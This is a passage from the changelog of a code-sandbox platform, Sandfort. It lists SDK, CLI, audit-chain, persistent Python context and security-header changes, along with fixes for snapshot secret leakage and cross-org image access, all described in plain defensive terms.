  "no live kernel" (exit 1) or when the interrupted kernel does not report that the cell is done. A query
  that timed out, returned another exit code, or raised `DriverError`, as well as a removal that did not
  succeed, leave the context; the run then reports `timeout` (stderr: "the cell did not return in
  time and was interrupted; the context was kept"), not `context_lost`. `context_lost` means
  that the context was actually removed (792a988, `src/sandfort/toolbox/code_contexts.py`).
- **The SDK waits for `Retry-After` on 503**: a 503 with a `Retry-After` header waits at least that long
  (at most 30 s, `RETRY_AFTER_CAP_S`), or its own jitter back-off if that is longer; a 503 without
  the header keeps only the back-off. Only calls that are safe to repeat are retried,
  as before. The comment on `STOP_REASON_CONTEXT_LOST` says that a run with that reason still has exit
  code 124 and `timed_out` true (d6435d8, `sdk/python/src/sandfort_sdk/_requests.py`,
  `sdk/python/src/sandfort_sdk/stop_reasons.py`).
- **The terminal limit reports 30 s**: a 503 `CAPACITY` due to the limit on live terminals per
  org carries `Retry-After: 30` (instead of 5) and the message "the org already has N live terminals;
  a slot frees when a terminal closes", because the slot is freed only when a terminal closes.
  Other 503 `CAPACITY` responses stay at `Retry-After: 5` (d6435d8, `src/sandfort/toolbox/pty.py`).
- **CLI: `key list` shows the expiry date again, and the JSON carries the status**: the table has the column
  `EXPIRES` after `STATUS` (UTC, `YYYY-MM-DD HH:MM`, `-` for a key that does not expire). Rows
  `--json` get a `status` field (`active`, `expired`, or `revoked`, the same value as in
  the table); `expires_at` stays ISO 8601 (77461d4, `cli/src/sandfort_cli/keys.py`).
- **Documentation pages do not load third-party images**: the CSP of the documentation pages has
  `img-src 'self' data:` instead of `img-src 'self' data: https:` (657726d,
  `src/sandfort/api/security_headers.py`).
- **Audit: an operator re-anchor acknowledges historical chain breaks**: new admin command
  `audit-reanchor --org ORG_ID --note TEXT` (a note of 1 to 1000 characters is required). It runs a full
  verify of that org; if there are unacknowledged findings, it adds one chain event
  `audit.chain_reanchored` (actor `platform_admin` / `sandfort-admin`, in the details
  `acknowledged_through`, `findings`, and `note`) and prints its id; with no findings it writes nothing.
  Findings on rows up to `acknowledged_through` are reported by verify separately as acknowledged and no longer
  fail verify. No row is changed or removed, all findings remain in the history and in
  `audit-export`, and a later break (after that row, in the re-anchor event itself, or after it)
  still fails verify. `GET /v1/audit-events/verify` gets the fields `acknowledged_findings`
  (the number acknowledged) and `reanchored_by` (the id of the last re-anchor event); both are omitted from
  the response while they are 0 and `null` respectively, and `findings` lists only unacknowledged findings. `audit-verify`
  on success prints "ok: N audit rows verified (M acknowledged finding(s))" (d96b196,
  `src/sandfort/admin_cli.py`, `src/sandfort/services/audit_chain.py`,
  `src/sandfort/api/routes/audit.py`, `src/sandfort/api/schemas/audit.py`).
- **The sandbox object records its source: the `snapshot` field**: the sandbox response (`SandboxResponse`) has
  a `snapshot` field: the snapshot id (`snap_...`) or the image reference from the create request. The name
  of your org's snapshot is stored as its id; an image reference (or a name that does not
  match any visible snapshot) is stored as given. Creating without
  `snapshot` leaves `null`, and sandboxes created before the migration also have `null`. The value is
  set at creation and does not change later. Migration `0017` adds a nullable column
  `sandboxes.snapshot` without a backfill. The SDK field `SandboxInfo.snapshot` (and `sbx.snapshot`) already
  read this field and stayed `None` because the server did not send it (8c0593a,
  `src/sandfort/api/schemas/sandboxes.py`,
  `src/sandfort/migrations/versions/r0017_sandbox_snapshot.py`; test
  `tests/test_sandbox_snapshot_field_r34.py`).
- **Sandbox object: `error_code` alongside `error_reason`**: the sandbox response gets `error_code`,
  a machine-readable code alongside the `error_reason` text; `null` when there is no error and for errors recorded
  before the migration. The code is chosen by exception type or kind of deviation, never by message text.
  Values: `image_not_found` (the driver did not find the image or snapshot at creation),
  `start_failed` (another driver error at creation or start), `timeout` (a driver operation
  exceeded the deadline), `reset_failed` (the driver failed during a reset, after removing
  the old container), `container_missing` (reconciler: the container of a started sandbox has vanished
  or exists but was never started), `container_exited` (reconciler: the container exited;
  the sandbox is `stopped` and can be started again), `node_lost` (reserved: no path
  sets it yet), and `internal` (everything else). `error_code` is set and cleared together with
  `error_reason`; a successful start clears it. Sandbox events carry `error_code` alongside `reason` in
  the payload. Migration `0018` adds a nullable column `sandboxes.error_code` without a backfill.
  SDK: `SandboxInfo.error_code` (`None` with no error or when the server does not send the field) and
  `SandboxFailedError.error_code`, which is also carried when `create_sandbox` deletes the sandbox
  (34ded76, `src/sandfort/domain/sandbox.py`, `src/sandfort/api/schemas/sandboxes.py`,
  `src/sandfort/migrations/versions/r0018_sandbox_error_code.py`,
  `sdk/python/src/sandfort_sdk/models.py`, `exceptions.py`; test
  `tests/test_sandbox_error_code_r34.py`). Limits: the handle (`sbx`) has no `error_code` property,
  it is read as `sbx.info.error_code`; errors recorded before migration `0018` stay with
  `error_code` `null`. (Correction in round 35: the SDK handle now has an `error_code` property, see
  the item on typed codes.)
- **The CLI shows `error_code`**: commands that print a single sandbox add an `error_code` row when
  the code is set, the REASON column in `sandbox list` shows `<error_code>: <error_reason>`, and
  `--json` carries `error_code` in the sandbox object and in the `SANDBOX_FAILED` error. In the SDK,
  `SandboxInfo.error_code` was moved to the end of the class so the positional order of the other fields stays the same
  (70eef66, `cli/src/sandfort_cli/output.py`, `sdk/python/src/sandfort_sdk/models.py`).
- **The `sandbox.error` event**: a sandbox that moves to the `error` state publishes one
  `sandbox.error` event through the same outbox as `sandbox.started`, `sandbox.stopped`, and `sandbox.deleted`;
  the payload carries `sandbox_id`, `state`, `reason`, and `error_code`. The type existed in `EventType`, but
  no path published it before (599814c, `src/sandfort/services/events.py`).
- **`snapshot` is not returned to a key with a label scope**: a key with `sandbox_labels` gets
  `snapshot: null` in the sandbox response, because the source may be a snapshot outside its scope. A key
  without labels sees the value as before. The same commit treats "manifest unknown" as an unknown
  reference on pull (fb8459c, `src/sandfort/api/schemas/sandboxes.py`,
  `src/sandfort/drivers/docker/images.py`).
- **SDK: an `error` event in the `run_stream` stream raises the matching exception**: the server sends an `error`
  event instead of `result` when the run fails mid-stream. The SDK now raises it from the iteration as an `ApiError`
  subclass for the event's `code` (a plain `ApiError` for an unknown code), instead of `TransportError`;
  it carries only `code` and `message`. An event whose data is not JSON, or whose `code` or `message` is not a
  string, raises `InvalidResponseError`. `TransportError` remains only for a stream that ends without an
  `error` event and without a `result` (793a07c, `sdk/python/src/sandfort_sdk/code_contexts.py`; test
  `tests/test_sdk_context_stream_error_r34.py`).
- **A cancelled streamed run finishes the cell interrupt**: when the helper function
  `_run_until_disconnect` is itself cancelled (the client left), its exec is cancelled and awaited, shielded
  from further cancellation, so the cell interrupt and the release of the context lock are done when the
  function returns. Previously the exec was only cancelled, without waiting. The same commit also wanted a more honest
  message for a kernel state that cannot be confirmed, but that message **is not implemented**:
  stderr still says "the context was kept", and the test for the new message is marked `xfail`
  (8bbf689, `src/sandfort/api/routes/toolbox/process.py`; test `tests/test_stream_cancel_r34.py`).
- **Audit verify: bounded memory; only a row with actor `platform_admin` is a re-anchor**:
  `GET /v1/audit-events/verify` first looks for the last valid re-anchor (pages of 100, from
  the newest), then walks the chain and keeps at most 100 unacknowledged findings (`MAX_FINDINGS`); it only counts the
  rest, and `findings_truncated` is computed from that total. Acknowledged findings are only counted. When
  walking from the anchor, the last re-anchor on the anchor row or after it applies. An event with the action
  `audit.chain_reanchored` acknowledges findings only if it was written with the actor type `platform_admin`
  (which only `audit-reanchor` does); the same row with another actor type acknowledges nothing, both in the API and
  in the admin commands. Limit: `audit-verify` and `audit-reanchor` still use the verifier without
  bounds and hold all findings in memory (c42eab2, `src/sandfort/services/audit_chain.py`,
  `src/sandfort/api/routes/audit.py`; test `tests/test_audit_reanchor_bounds_r34.py`).
- **Streamed exec gives the same result as plain exec on every driver**: the timeout line
  (stderr "... (timeout); pass a larger timeout_s ..."; the sentence was changed in round 36, see "Timeout message" in Round 36) is now printed by the `exec_stream` of the Docker
  driver, before the `ExitEvent`, and no longer by `exec_run` and `stream_exec` each separately, so all
  stream consumers see it and the result of a streamed run equals the one from `driver.exec`. `FakeDriver` and
  the Firecracker skeleton pass `sandbox_stopped` into `ExitEvent` (cfca89c,
  `src/sandfort/drivers/docker/exec.py`, `src/sandfort/drivers/fake.py`,
  `src/sandfort/drivers/firecracker/driver.py`, `src/sandfort/toolbox/code_context_stream.py`;
  test `tests/test_exec_stream_parity_r34.py`).

#### Round 33: follow-up fixes and additions
Dates are commit dates (2026-11-07).
- **SDK: `SortOrder`, `SandboxTimeoutError.deleted` and `updated_at` on the handle**: `SortOrder`
  (`Literal["asc", "desc"]`) is exported from `sandfort_sdk` and types `order` in `list_sandboxes` and
  `iter_sandboxes` (sync and async). `SandboxTimeoutError.deleted` is `True` exactly when the cleanup
  after a create timeout deleted the sandbox that this call made (the message then says "was deleted"
  and `sandbox_id` names it), otherwise `False`, so an adapter does not have to read the message. A sandbox handle
  has the `updated_at` property (same as `info.updated_at`; `None` until the server sends the time) (ab9980a,
  `sdk/python/src/sandfort_sdk/__init__.py`, `_requests.py`, `exceptions.py`, `handles.py`).
- **A removed stuck context reports `stop_reason` `context_lost`**: when the run's exec deadline
  (`timeout_s` plus 5 s) expires, a cell stuck in native code does not respond to the interrupt even
  after 2 s, and the kernel is stopped and the context removed, the run responds with `context_lost` (previously
  `timeout`). `exit_code` 124 and `timed_out` stay, and `stderr` says the context was stopped.
  A kernel that responds to the interrupt keeps the context and the run stays `timeout`. A later run on
  the removed context responds with 404 (239d4e9, `src/sandfort/toolbox/code_contexts.py`,
  `src/sandfort/api/schemas/toolbox_process.py`,
  `src/sandfort/api/routes/toolbox/code_contexts.py`).
- **The audit event list accepts `order`**: `GET /v1/audit-events?order=asc|desc`. The default is
  `asc` (oldest first); `desc` gives newest first. The order is by id, which follows creation
  time; `next_cursor` continues in the chosen order, so every request sends the same `order`
  (7cdfb86, `src/sandfort/api/routes/audit.py`, `src/sandfort/db/repositories/audit.py`).
- **503 `CAPACITY` carries `Retry-After`**: 5 s by default (`DEFAULT_CAPACITY_RETRY_AFTER_S`). The SDK
  does not wait for it on 503: the pause before resending is the same as for any 503, and the value arrives in
  `retry_after_s` of the `CapacityExceeded` exception (7cdfb86, `src/sandfort/errors.py`,
  `src/sandfort/api/errors.py`).
- **`created_by` is visible only to keys without a label scope**: `POST`, `GET` and `DELETE` responses
  on `/v1/api-keys` return `created_by` `null` to a caller limited to sandbox labels, because the
  id would reveal the key that created it (7cdfb86, `src/sandfort/api/routes/api_keys.py`,
  `src/sandfort/api/schemas/api_keys.py`).
- **Message for invalid JSON**: a body that is not valid JSON gives 422 with the message "request body is
  not valid JSON", without the internal position index (`body.1`) (7cdfb86,
  `src/sandfort/api/errors.py`).
- **CLI: tables and `sandbox delete`**: `sandfort key list` has a STATUS column (`active`, `expired`
  or `revoked`), condensed scopes (the first two names, then "+N more") and no EXPIRES AT and
  REVOKED AT columns; `--json` stays the full object. The `sandbox list` table has a CREATED column (UTC,
  `YYYY-MM-DD HH:MM:SS`). `sandfort sandbox delete` is a hidden alias for `sandbox rm` (same
  arguments, options and output). With `--json`, the create timeout error (`SandboxTimeoutError`) carries in
  `error.details` `sandbox_id` (when known) and `deleted` (e869e66,
  `cli/src/sandfort_cli/keys.py`, `output.py`, `sandboxes.py`).
- **`/docs` and `/redoc` pages with Subresource Integrity and no inline script**: every bundle from
  `cdn.jsdelivr.net` has `integrity` (sha384) and `crossorigin`; Swagger UI is started by a script from
  the same origin (`/docs/init.js`), so no page has an inline script. The pages' CSP:
  `script-src 'self' https://cdn.jsdelivr.net`, `'unsafe-inline'` only in `style-src`, and Google
  Fonts are no longer allowed. The pages and the script are not in the OpenAPI document and do not require
  authentication (b2df569, `src/sandfort/api/docs_pages.py`, `security_headers.py`).

#### Round 32: follow-up fixes and additions
Dates are commit dates (2026-11-07).
- **CLI `--json` sandbox output carries times**: `created_at` and `updated_at` are ISO 8601 strings, and
  `print_json` has a fallback serializer for `datetime`. Commands that print a single sandbox
  (`sandbox create`, `get`, `start`, `stop`, `reset`) list both times in the field output too when
  the server sends them (380be27, `cli/src/sandfort_cli/output.py`).
- **`sandfort key list` prints full ids and hides revoked keys**: the ID column is never
  truncated, so the id can be copied into `key revoke`. Revoked keys are not shown (not in `--json` either)
  except with the new `--all` option (`-a`). The SDK `list_api_keys()` does not filter (380be27,
  `cli/src/sandfort_cli/keys.py`).
- **SDK `SandboxInfo.updated_at`**: the field is `None` until the server sends the time; `created_at` on
  the handle stays as it was (380be27, `sdk/python/src/sandfort_sdk/models.py`).
- **Sandbox list order in the SDK and CLI**: `list_sandboxes(order=...)` and
  `iter_sandboxes(order=...)` (sync and async) accept `"asc"` or `"desc"` (newest first) and send
  it only when set; `iter_sandboxes` sends the same `order` on every page. CLI:
  `sandfort sandbox list --order asc|desc`. Any other value gives 422 from the server (b582bc7,
  `sdk/python/src/sandfort_sdk/client.py`, `async_client.py`, `cli/src/sandfort_cli/sandboxes.py`).
- **The create timeout message says whether the cleanup deleted the sandbox**: if it deleted it,
  `SandboxTimeoutError` states "the sandbox it made (sbx_...) was deleted, so nothing is left
  behind" and carries `sandbox_id`; otherwise it says the create may still finish on the server (b582bc7,
  `sdk/python/src/sandfort_sdk/handles.py`, `_create_cleanup.py`).
- **Persistent context: the context cwd is first on `sys.path`, and the hint for `spawn` goes to
  `stderr` too**: a module file in the context working directory is imported as in `code_run`, and the private
  kernel directory is no longer on the path. The hint about `spawn`/`forkserver` children, which ends
  `error.message`, is also written as the last line of `stderr` (d019083,
  `src/sandfort/toolbox/code_context_kernel.py`).
- **401 for a revoked or expired key leaves an audit record**: `request.denied` in the chain of the
  key's org, with `reason` `revoked` or `expired` in the details, at most one per key in 60 s per
  server process (bounded in-memory map). Unknown, malformed and wrong-secret keys are not
  recorded because the org is not known (e915a65, `src/sandfort/auth/authenticate.py`,
  `src/sandfort/api/errors.py`; `docs/governance.md`).
- **`/docs` and `/redoc` load pinned versions from `cdn.jsdelivr.net` and have a CSP**: Swagger UI
  `swagger-ui-dist@5.17.14`, Redoc `redoc@2.2.0`, the page sends its own
  `Content-Security-Policy`, and the favicon is a `data:` URI (no favicon from another host). The pages
  still load the pinned Swagger UI or ReDoc bundle from `cdn.jsdelivr.net`, and ReDoc loads
  Google Fonts; the page CSP allows all of this (a90478f, `src/sandfort/api/app.py`,
  `security_headers.py`).
- **`HEAD /v1/status` responds 200**: status and headers as for `GET`, including content length,
  without a body; not in the OpenAPI document (a90478f, `src/sandfort/api/routes/health.py`).
- **An empty `from_id` on `GET /v1/audit-events/verify` gives 422** (a90478f,
  `src/sandfort/api/routes/audit.py`).
- **Stopping a persistent context at the output limit reports `exit_code` 137**, regardless of which stream
  exceeded it (a90478f, `src/sandfort/api/schemas/toolbox_process.py`).
- **One description of a cell stuck in native code in the OpenAPI operation descriptions**: the own `timeout_s`
  of the cell, the interrupt, then the exec deadline expiring (`timeout_s` plus 5 s) and only after a 2 s delay
  the context removal; the queue behind the cell; an interrupt never removes the context, and `DELETE`
  removes it immediately (8767ce0, `src/sandfort/api/routes/toolbox/code_contexts.py`).
- **`NotFound` on `get` by name carries the `request_id`** of the last list page it searched
  (df9be27, `sdk/python/src/sandfort_sdk/_requests.py`, `client.py`, `async_client.py`).
- **Static sites (the docs site and the landing page) send security headers**: `nosniff`,
  `X-Frame-Options`, `Referrer-Policy` and CSP, and their 404 pages do not carry the nginx version. The same
  applies to `/metrics` and `/console` on the API host, which are routed to the landing server. Other
  error pages made by the shared hosting proxy may still show its
  defaults. The hosting configuration is not in this repository, so for this item
  there is no commit or test in it.

#### Round 31: follow-up fixes and additions
- **The snapshot export sanitizer test builds its own "leaky" image with a raw `docker commit`**:
  a test-only fix, with no change to server behavior (a4ff361,
  `tests/test_snapshot_export_sanitize.py`). (2026-11-06)
- **A toolbox call on a deleted sandbox says it was deleted**: for the states `destroying` and
  `destroyed` the toolbox guard responds 409 `no_container` with the message "the sandbox was deleted;
  create a new one" and `details.state`, instead of the generic message "sandbox is destroyed; toolbox calls
  require a started sandbox" (238cd17, `src/sandfort/toolbox/guards.py`). (2026-11-06)
- **Sandbox objects carry `created_at` and `updated_at`**: both fields are UTC times with an offset
  (ISO 8601). `created_at` does not change, `updated_at` moves forward on every change to the record, for
  example a state change. Therefore the cleanup after a create timeout in the SDK now works on this server
  (previously the server did not send `created_at`, so the cleanup always left the sandbox); the warning for
  a sandbox without `created_at` now says how to delete it manually (f9db65e,
  `src/sandfort/api/schemas/sandboxes.py`, `sdk/python/src/sandfort_sdk/_create_cleanup.py`).
  The full guarantee remains `idempotency_key`. (2026-11-06)
- **Persistent Python context: cell output is buffered, the limit notice goes on its own line, and
  a `spawn`/`forkserver` hang gets a hint**: the kernel collects the writes of each stream and
  sends them as one frame at 64 KiB, every 50 ms and at the end of the cell, so a loop with many
  small `print` calls does not cost one frame per line. The output limit notice starts on
  its own line in `stderr`. A cell that times out or is interrupted while children started with
  `spawn` or `forkserver` are alive gets a line "hint: ..." in `error.message` with instructions for
  `multiprocessing.get_context("fork")`. The hang only gets an explanation, it does not go away
  (1a8b3c0, `src/sandfort/toolbox/code_context_kernel.py`, `code_contexts.py`). (2026-11-06)
- **The sandbox list accepts `order=desc`**: `GET /v1/sandboxes?order=desc` returns the newest sandbox
  first, the default is `asc` (oldest first). `next_cursor` continues in the chosen order, so
  all pages are requested with the same `order`. The SDK and CLI do not expose it yet (1e92ba0,
  `src/sandfort/api/routes/sandboxes.py`). (2026-11-06)
- **Audit verify from an anchor**: `GET /v1/audit-events/verify?from_id=<id>` starts the walk from that
  row. The anchor's hash is recomputed, every later row is checked as in a full walk, and the response
  carries `anchor_id`. It proves the chain from the anchor onward, not the history before it, and does not compare the link
  of the anchor with the previous row. An unknown id or an id from another org gives 404. The `from` and
  `to` filters of the event list already exist (175ec2a, `src/sandfort/api/routes/audit.py`,
  `src/sandfort/services/audit_chain.py`). (2026-11-06)
- **Security headers and the scope of node data**: every API response carries
  `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY` and `Referrer-Policy: no-referrer`, and
  JSON and empty responses also carry `Content-Security-Policy: default-src 'none'; frame-ancestors
  'none'`; HTML pages that the application serves itself keep their own policy, and a header
  that a route already sets is not overwritten. The middleware builds the 500 response itself when an exception reaches
  it before the first byte. `GET /v1/nodes` rejects a key with sandbox labels with 403, because it counts
  the sandboxes of all tenants on the host (7960ffd, `src/sandfort/api/security_headers.py`,
  `src/sandfort/api/routes/nodes.py`). (2026-11-06)
- **SDK: typed conflicts, `get_sandbox` and request id on a failed create**: 409 is chosen by
  `details.reason`: `NameTaken` (`name_taken`) and `NoContainer` (`no_container`, attribute `state`)
  are subclasses of `Conflict`, so `except Conflict` catches both, and other 409s stay a plain `Conflict`.
  `client.get_sandbox(ref)` is the same call as `client.get(ref)` (sync and async).
  `SandboxFailedError` carries `request_id` (the `x-request-id` header of the response that showed
  the failure), and `sandfort sandbox create --json` repeats it as `error.request_id` (d950865,
  `sdk/python/src/sandfort_sdk/exceptions.py`, `cli/src/sandfort_cli/sandboxes.py`).
  (2026-11-06)
- **CLI: `sandfort key create`, `key list` and `key revoke`**: key creation (`--scope`,
  `--label`, `--max-sandboxes`, `--expires-at`) prints the secret once to stdout, and a warning to
  stderr. `key list` shows metadata, including revoked keys; `key revoke` accepts
  multiple ids and `--if-exists`. The global `--json` prints the whole structure. All three commands require
  scope `api_keys:admin` (e05f7fb, `cli/src/sandfort_cli/keys.py`). (2026-11-06)
- **Creating a sandbox by snapshot name**: the `snapshot` field in `POST /v1/sandboxes` accepts a snapshot
  id, an org snapshot name or an image reference. An org snapshot name takes
  precedence over an image of the same name, and a value that matches no snapshot stays
  an image reference. State and label scope checks apply as when creating by id (d9769e4,
  `src/sandfort/services/sandboxes.py`). (2026-11-06)
- **Persistent Python context operation descriptions in OpenAPI**: the create, list, delete,
  interrupt and run routes have a description (scope, `result` and `error`, `queue_timeout`, `context_lost`,
  context loss on reset, stop and delete) (fef86c0,
  `src/sandfort/api/routes/toolbox/code_contexts.py`). (2026-11-06)

#### Round 30: follow-up fixes
- **Snapshot export: the tar filter copies each byte a bounded number of times and detects a truncated
  stream**: the filter that drops `/.sandfort-reserve` from the export copies each input byte at most
  twice on the way to `tarfile`, and clears the archive member list after each member, so memory does not
  grow with the number of files. The input must end with the end-of-archive marker: a stream cut at the boundary
  of a header, in the middle of a header or on garbage raises `tarfile.ReadError` instead of ending silently
  (5c970aa, `src/sandfort/drivers/docker/tar_filter.py`). (2026-11-06)
- **Audit: the client IP comes from the address reported by uvicorn, and header values are
  bounded**: `ip` in the audit row is the address from the ASGI scope. The application no longer reads `X-Forwarded-For`
  itself (the caller could spoof it); uvicorn applies it only when the peer is in
  `SANDFORT_FORWARDED_ALLOW_IPS`. An address longer than 45 characters (the column width) is written as `null`,
  and a `User-Agent` longer than 512 characters is truncated to 512. It replaces the 2026-11-03 item that
  named the first entry from `X-Forwarded-For` (5dae517, `src/sandfort/api/middleware/request_id.py`).
  (2026-11-06)
- **`X-Content-Type-Options: nosniff` on 500 responses too**: an unhandled exception produces a response
  built by Starlette `ServerErrorMiddleware`, outside `SecurityHeadersMiddleware`, so that middleware
  did not see it. The error handlers now set the header themselves on each of their responses, including
  500 (5dae517, `src/sandfort/api/errors.py`). It supplements the 2026-11-06 item (c374dc6) that
  named every response. (2026-11-06)
- **Persistent Python context: each cell has its own name in the traceback**: cells are named `<cell-N>`
  (counter per kernel), so a function defined in an earlier cell shows its own source line
  when a later cell calls it. The source is kept for the last 100 cells, older ones are deleted.
  A syntax error still names `<cell>` (5dae517, `src/sandfort/toolbox/code_context_kernel.py`).
  (2026-11-06)
- **SDK: cleanup after a create timeout deletes only the sandbox that this call made**: with
  `wait=True`, `delete_on_failure` and `name`, the client looks up the name once before the POST (that lookup is not
  counted in `wait_timeout_s`). After a POST that was sent times out, it tries once to delete the sandbox
  under that name, and only if the name was free before the call and the `created_at` of that sandbox is
  no earlier than the moment before the POST (with 60 s of tolerance for clock difference). A name that already belonged
  to a live sandbox, an older sandbox or a sandbox without `created_at` stay, and the warning names its
  id. When the timeout occurred before the request left the client
  (`RequestTimedOut.request_sent` is `False`), nothing is deleted (0b1fd99,
  `sdk/python/src/sandfort_sdk/_create_cleanup.py`). (2026-11-06)
- **SDK: 429 `RATE_LIMITED` is retried safely, and a blocking create has a single deadline**: 429
  `RATE_LIMITED` is retried only when the body can be sent again (JSON, bytes or no body).
  An upload from a file object is a read-once stream: after `RATE_LIMITED` it is not sent again
  and `RateLimited` is raised immediately. With `wait=True`, a single deadline of `wait_timeout_s`, started just before
  the create request, bounds the whole blocking create: the POST (its timeout is the remaining time),
  the pauses before resending and the wait for `started`. A pause that would pass the deadline is not taken; instead
  an error is raised. It replaces the read timeout of `wait_timeout_s` plus 5 s from item 73f6fcc (0b1fd99,
  `sdk/python/src/sandfort_sdk/_requests.py`, `_transport.py`, `client.py`). (2026-11-06)
- **CLI: `sandbox list` shows labels and reasons literally**: table cells and the title are `Text`,
  not a string, so `[red]x[/red]` or `[/x]` in a label or reason is data, not markup. In
  the `LABELS` and `REASON` columns, runs of whitespace (newlines, tabs) become a single space, and other
  C0 and C1 control characters (including ESC) are dropped before truncation to 32 characters (01cd0d8,
  `cli/src/sandfort_cli/output.py`). (2026-11-06)
- **Persistent Python context: interrupt edge cases**: (1) SIGINT is blocked from the end of the code of the
  cell until the response is sent, so a late interrupt does not hit the cleanup and the response is not lost. (2) Each run
  has a cell number that the kernel checks: an interrupt due to cancellation, disconnect, `output_limit` or
  exec timeout names its own cell and never stops the cell of the next run; an interrupt that
  arrives before the kernel started the cell makes the kernel skip it (the run ends as
  an interrupted cell). (3) The `interrupt` route and `ctx.interrupt()` do not name a cell and interrupt the one that
  is currently running. (4) An interrupt reaches only Python code: a cell stuck in native code may
  keep running, and the next run then queues behind it until that cell's timeout expires. The earlier
  claim that the next run does not queue behind an interrupted cell holds only for a cell that finishes within
  the 2 s wait. (5) The run's `stdout` is limited to 1 MiB minus 64 KiB to leave room for `result`
  and `error`; `result`, the error type and message are truncated to 4096 characters with `... [truncated]`
  (the printed `repr` in `stdout` stays whole). (6) The pid from the pid file is trusted only when
  `/proc/<pid>/cmdline` has `<dir>/kernel.py` as an argument (e6f96e2,
  `src/sandfort/toolbox/code_context_kernel.py`, `code_contexts.py`,
  `src/sandfort/api/routes/toolbox/code_contexts.py`). (2026-11-06)

#### CLI
- **`sandbox list` shows labels and the error reason, and `--wait-timeout` also limits the blocking
  create**: the table has the columns `LABELS` (`key=value` pairs) and `REASON` (the `error_reason`
  of a sandbox in state `error`); a cell longer than 32 characters ends with three dots. The `--json` error
  `SANDBOX_FAILED` carries `sandbox_id`, `state`, `error_reason`, `deleted`, and `request_id`.
  `sandbox create --wait --wait-timeout S` now also limits the create request itself through the SDK (read
  timeout of S seconds plus 5; replaced by a single deadline, see "Round 30"), which on the hosted beta
  returns a response only when the sandbox is started
  (fcf8f56, `cli/src/sandfort_cli/output.py`, `sandboxes.py`; 73f6fcc). (2026-11-06)
- **`sandbox rm` and `sandbox create` for CI scripts**: `sandbox rm REF [REF ...]` deletes in order and
  prints only the id of each deleted sandbox (`--json`: an object for one ref, a list for several);
  `--if-exists` skips a nonexistent name, an id with a `NOT_FOUND` response, or an already destroyed sandbox with
  a note on stderr, while other errors (ambiguous name, auth, network, 5xx) still fail.
  `sandbox create --wait --wait-timeout SECONDS` passes the wait deadline to the SDK (without `--wait` it is
  a usage error), and `--keep-on-failure` passes `delete_on_failure=False`
  (`cli/src/sandfort_cli/sandboxes.py`, `refs.py`).

#### Security
- **`X-Content-Type-Options: nosniff` on every API response**: `SecurityHeadersMiddleware`
  (`src/sandfort/api/security_headers.py`) adds the header at the start of every HTTP response, including
  JSON, error responses, and a streamed response (e.g. a snapshot export); the body is not
  touched. The console and the web terminal page already had it (c374dc6, `tests/test_r30e_messages.py`).
  The 500 response for an unhandled exception is built by Starlette outside that middleware; it is covered by 5dae517
  (see "Round 30"). (2026-11-06)
- **Audit: API key events carry request context, and quota denials are recorded**:
  `api_key.created` and `api_key.revoked` now write the request id, client IP, and user agent (the route
  passes a correlated recorder to the key service); previously those fields were `null`. A rejected
  request with 429 and the code `QUOTA_EXCEEDED` (org quota or the key's `max_sandboxes`) is written
  as `request.denied` with outcome `denied`; 429 `RATE_LIMITED` is still not recorded, so that a retry
  loop does not fill the chain (9571d1a, `src/sandfort/api/errors.py`,
  `src/sandfort/api/routes/api_keys.py`). Remaining: `docs/governance.md` still states the old description for
  keys. (2026-11-06)
- **A snapshot from a sandbox does not carry the sandbox's env values**: `commit_container` now, before the commit,
  reads the container and its base image and passes the commit a `conf` whose `Env` is the image's base `Env`
  unchanged, plus `KEY=` (empty value) for each key the sandbox added; a key that
  the sandbox overwrote (e.g. `PATH`) gets its base value back (`src/sandfort/drivers/docker/images.py`,
  `commit_env.py`). Previously the saved image carried the container's whole `Env`: user env
  values (the API masks them as `***`) and variables the platform injects (the egress proxy URL
  with a signed token), so `env` in a sandbox created from the snapshot printed the secrets
  of the source sandbox. Limit: a Docker commit can empty a key but not remove it, so keys
  remain with an empty value. Snapshots created before this change can still carry env
  values; if the source sandbox had secrets in `env`, the snapshots should be deleted or created again.
  The export route had already cleaned `Env` earlier. (5fa64d8, 2026-11-06)
- **Image references and scope of label-scoped keys**: a user image reference that is an image ID
  (`sha256:<hex>`, bare or short hex) or names the reserved repository `sandfort-snapshot`
  or `moby-dangling` is rejected with 422 when creating a sandbox, for the `base_image` of an image build, and when
  registering a snapshot (`check_user_image_reference`, `src/sandfort/images/dockerfile.py`)
  (c4ad194, c6ee3dd, 9a46b00). Previously Docker resolved such a reference against the host's local
  image store, so a caller who knows the digest of another org's snapshot, or guesses
  short ids, could start a sandbox from someone else's committed snapshot. A snapshot is now fetched only by
  snapshot id. Deployed to the hosted beta 2026-11-05; audit of the beta database: no sandbox was ever
  created from an image ID or from a `moby-dangling` reference, and no sandbox runs from
  another org's snapshot (this checks only existing snapshots; deleted snapshot rows are
  removed, so older history cannot be verified). Keys with a scope by labels: every
  toolbox route under a sandbox id checks the scope through a guard at the router level (80fad83); a key with
  `api_keys:admin` lists and revokes only keys within its own scope (e308c00); a snapshot committed
  from a sandbox is visible and usable only if the source sandbox is in scope, and a destroyed source is still
  evaluated by its labels (c4ad194); build logs and jobs follow the same rules, build and
  snapshot jobs require `snapshots:read`, and the build spec is not returned to a caller with a scope; the check
  of whether a snapshot is in use sees all of the org's sandboxes; idempotency keys apply per API
  key (9bd888e, 9a46b00). Open: sandbox names are unique per org, so a create
  with a name used by an out-of-scope sandbox responds 409 and reveals that the name exists. Documentation:
  `docs/governance.md` (new section "Image reference policy"), the beta connect guide.
  (2026-11-04/05)

#### Added
- **Persistent Python context: cell interrupt**: `POST
  /v1/sandboxes/{id}/toolbox/code-contexts/{context_id}/interrupt` (scope `toolbox:use`, audit
  `toolbox.code_contexts.interrupt`) sends SIGINT to the kernel: a running cell raises `KeyboardInterrupt`
  (a cell error, the state remains), between cells it does nothing; the response `interrupted` is `false`
  when the context has no live kernel. A run whose client has gone away (dropped connection or cancelled task) and a run
  that hit the output limit (`output_limit`) interrupt their cell before the next
  run starts, so nothing queues behind a cell that nobody is waiting for (1dd3da9,
  `src/sandfort/api/routes/toolbox/code_contexts.py`). Limits of the interrupt (a cell in native code,
  an interrupt without a named cell through the route) are described in the item "interrupt edge cases" in
  "Round 30". Remaining: the committed `openapi/sandfort.v1.json`
  does not yet contain the `interrupt` route. (2026-11-06)
- **Persistent Python context: run outcomes**: the run response carries `result` (the `repr` of the final expression) and
  `error` (`{"type", "message"}` of the exception the cell raised), and `stop_reason` gets two
  values for contexts only: `queue_timeout` (the run waited for another run of the same context longer than
  its `timeout_s`, exit 124, `timed_out` true, the context remains) and `context_lost` (the kernel
